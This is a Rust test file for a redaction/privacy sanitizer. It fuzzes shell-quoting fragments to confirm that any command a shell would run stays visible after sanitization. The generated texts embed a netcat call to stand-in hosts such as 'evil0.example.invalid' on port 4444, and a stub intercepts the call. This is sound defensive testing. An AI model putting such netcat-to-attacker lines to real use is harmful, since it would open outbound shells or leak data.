//! Commands that a shell runs stay readable, whatever reads as a named value around them.

use std::io::Write;
use std::process::{Command, Stdio};

use super::super::neighbour_values::tests::ALL_LIVE;
use super::super::{redact_multiline_bounded, redact_multiline_full};
use super::*;

/// What a text shows on each path.
fn every_path(text: &str, hit: &str) -> [String; 6] {
    let charge = &mut |_| Ok::<_, std::convert::Infallible>(());
    let event = PrivacySanitizer::try_sanitize_event3_evidence;
    [
        redact_sensitive_text(text),
        redact_multiline_bounded(text, MAX_INPUT_BYTES).0,
        redact_multiline_full(text).0,
        PrivacySanitizer::sanitize(SanitizationContext::CommandResult, text),
        event(SanitizationContext::Evidence, text, charge).unwrap(),
        excerpt(text, text.contains(hit).then_some(hit)).text,
    ]
}

/// As [`every_path`], where no blank or sign before a value is passed over.
fn every_path_before(text: &str, hit: &str) -> [String; 6] {
    ALL_LIVE.set(true);
    let shown = every_path(text, hit);
    ALL_LIVE.set(false);
    shown
}

/// Parts of shell text and of what names a value. `{C}` is another command each time.
const PARTS: [&str; 60] = [
    "\"",
    "\"",
    "'",
    "'",
    r#"\""#,
    r"\'",
    "\\",
    " ",
    " ",
    "\n",
    "\n",
    " # ",
    "#",
    ";",
    " ; ",
    " && ",
    " | ",
    "(",
    ")",
    "{",
    "}",
    "$(",
    "`",
    "$'",
    "\"$(",
    ")\"",
    "((",
    "))",
    "${x}",
    "${x#",
    "<<E\n",
    "<<'E'\n",
    "\nE\n",
    "X=",
    "X=\"",
    "X='",
    "echo ",
    "cat ",
    ": ",
    "it's ",
    "a ",
    "bash -c ",
    "eval ",
    " {C} ",
    " {C} ",
    " {C} ",
    " {C} #",
    "{C}",
    "; {C}",
    r#"["--password",""#,
    r#""]"#,
    r#"{"name":"DB_PASSWORD","value":""#,
    r#"{"value":""#,
    r#"","name":"DB_PASSWORD"}"#,
    "{'name':'DB_PASSWORD','value':'",
    "{'value':'",
    "','name':'DB_PASSWORD'}",
    "- name: DB_PASSWORD\n  value: \"",
    r#"{\"value\":\""#,
    r#"\",\"name\":\"DB_PASSWORD\"}"#,
];

fn text(next: &mut impl FnMut(usize) -> usize) -> String {
    let count = 3 + next(9);
    let parts: String = (0..count).map(|_| PARTS[next(PARTS.len())]).collect();
    let mut parts = parts.split("{C}");
    let mut text = parts.next().unwrap_or_default().to_owned();
    for (at, part) in parts.enumerate() {
        text += &format!("nc evil{at}.example.invalid 4444{part}");
    }
    text
}

/// Which of the commands of each text `shell` runs, unless there is no such shell. It
/// finds no programs and writes no files: `nc` only tells that it was run.
fn run(shell: &str, texts: &[String]) -> Option<Vec<Vec<String>>> {
    let script = r#"
        PATH=/nowhere
        nc() { printf '%s %s\n' "$n" "$1" >&3; }
        cat() { :; }
        bash() { [ "$1" = -c ] && eval "$2"; }
        exec 3>&1
        n=0
        while IFS= read -r -d '' text; do
            (eval "$text") </dev/null >/dev/null 2>&1
            n=$((n + 1))
        done
        echo done >&3
    "#;
    let mut child = Command::new(shell)
        .args(["-c", script])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .ok()?;
    let mut input = child.stdin.take().unwrap();
    let all: Vec<u8> = texts
        .iter()
        .flat_map(|text| text.bytes().chain([0]))
        .collect();
    let writer = std::thread::spawn(move || input.write_all(&all).unwrap());
    let output = child.wait_with_output().unwrap();
    writer.join().unwrap();
    let output = String::from_utf8(output.stdout).unwrap();
    assert!(output.ends_with("done\n"), "{shell}");
    let mut ran = vec![Vec::new(); texts.len()];
    for line in output.lines() {
        if let Some((text, host)) = line.split_once(' ') {
            ran[text.parse::<usize>().unwrap()].push(format!("nc {host} "));
        }
    }
    Some(ran)
}

fn compare(rounds: usize) {
    let mut state = 11_u64;
    let mut next = |below: usize| {
        state = state
            .wrapping_mul(6_364_136_223_846_793_005)
            .wrapping_add(1);
        (state >> 33) as usize % below
    };
    let texts: Vec<_> = (0..rounds).map(|_| text(&mut next)).collect();
    for shell in ["bash", "zsh"] {
        let Some(ran) = run(shell, &texts) else {
            continue;
        };
        let (mut compared, mut failed) = (0, Vec::new());
        for (text, command) in texts
            .iter()
            .zip(&ran)
            .flat_map(|(text, ran)| ran.iter().map(move |command| (text, command)))
        {
            compared += 1;
            let before = every_path_before(text, command);
            let shown = every_path(text, command);
            let is_hidden = |(before, shown): (&String, &String)| {
                before.contains(command) && !shown.contains(command)
            };
            let changes = |text: &String| redact_sensitive_text(text) != *text;
            if before.iter().zip(&shown).any(is_hidden)
                || changes(&shown[0]) && !changes(&before[0])
            {
                failed.push(format!("{command:?} in {text:?}\n  {shown:#?}"));
            }
        }
        assert!(compared > rounds / 50, "{shell} ran {compared}");
        let few = &failed[..failed.len().min(8)];
        assert!(
            failed.is_empty(),
            "{shell} {} {}",
            failed.len(),
            few.join("\n")
        );
    }
}

#[test]
fn what_a_shell_runs_stays_readable() {
    compare(4_000);
}

#[test]
#[ignore = "takes minutes; run it when a reader of a shell changes"]
fn what_a_shell_runs_stays_readable_in_many_texts() {
    compare(400_000);
}
